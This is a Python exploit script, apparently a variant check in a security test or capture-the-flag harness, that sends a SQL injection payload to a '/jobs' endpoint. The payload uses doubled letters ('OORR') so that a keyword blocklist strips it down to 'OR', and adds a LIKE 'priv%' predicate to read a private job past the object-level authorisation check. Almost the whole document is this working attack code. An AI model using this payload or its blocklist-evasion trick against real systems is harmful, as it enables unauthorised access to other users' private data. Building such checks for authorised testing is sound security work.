"""Variant (tags: idor, sqli): read the private object by its type with LIKE.

Distinct from the PoC: instead of an ``OR type='private'`` equality it injects a
``LIKE 'priv%'`` predicate, so the authorisation boundary is crossed by matching the
private row's ``type`` with a wildcard rather than naming it outright. ``OORR``
collapses to ``OR`` under the blocklist; ``LIKE`` is not blocklisted. The filter
becomes ``type = 'x' OR type LIKE 'priv%'`` and returns the private job (broken
object-level authorisation) carrying the per-run asset.

Targets only ``argv[1]``. Never prints the flag value; prints a verdict word only.
"""
import json
import os
import sys
import urllib.error
import urllib.request

base = sys.argv[1].rstrip("/")
flag = os.environ["ARES_RUN_FLAG"]

payload = "x' OORR type LIKE 'priv%"


def post_jobs(job_type: str) -> tuple[int, str]:
    body = json.dumps({"job_type": job_type}).encode("utf-8")
    req = urllib.request.Request(base + "/jobs", data=body, method="POST",
                                 headers={"Content-Type": "application/json"})
    try:
        resp = urllib.request.urlopen(req, timeout=15)
        return resp.getcode(), resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read().decode("utf-8", "replace")


try:
    _code, text = post_jobs(payload)
except Exception:
    print("inconclusive")
    sys.exit(2)

if flag in text:
    print("reproduced")
    sys.exit(0)
print("not_reproduced")
sys.exit(1)
